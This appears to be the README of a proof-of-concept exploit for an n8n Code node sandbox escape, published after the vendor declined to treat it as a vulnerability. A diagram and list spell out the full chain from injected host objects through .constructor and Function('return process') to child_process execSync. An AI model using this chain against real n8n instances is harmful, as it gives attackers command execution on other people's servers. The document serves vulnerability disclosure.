n8n8shell VM Sandbox Escape → Remote Code Execution

**Disclosure: This vulnerability was reported to the n8n security team. They reviewed it and responded that it does not qualify as a security vulnerability. Since the vendor does not consider this a security issue, this PoC is being published publicly.**

Proof-of-concept exploit for a sandbox escape vulnerability in n8n's JavaScript task runner. The Code node sandbox uses node:vm with prototype hardening, but host-realm objects injected into the context expose their .constructor — the host Function — which compiles and executes code outside the sandbox, achieving full RCE on the runner host.

Affected: **n8n 1.70.0 – 3.6.0  **

💀 The Escape
  Sandbox (node:vm)                    Host Realm
  +---------------------+              +---------------------+
  |                     |  .constructor |                     |
  |  require -----------+------------->|  Function (host)    |
  |  Buffer  -----------+------------->|                     |
  |  setTimeout --------+------------->|  ('return process') |
  |  TextDecoder -------+------------->|        |            |
  |  ... 14 objects     |              |        v            |
  |                     |              |  process.mainModule |
  |  X frozen Function  |              |  .require('child_   |
  |  X frozen Object    |              |   process')         |
  |  X no eval          |              |  .execSync('whoami')|
  |  X no __proto__     |              |        |            |
  |                     |              |        v            |
  |  "Hardened sandbox" |              |     Game Over       |
  +---------------------+              +---------------------+
Why it works:

n8n injects 14+ host-realm objects into the sandbox (require, Buffer, setTimeout...)
.constructor on any of them → host-realm Function (not the frozen sandbox copy)
Function('return process')() compiles and runs in the host realm
process.mainModule.require('child_process') bypasses the allowlist entirely
Every "protection" in the sandbox is irrelevant — they all guard the wrong realm
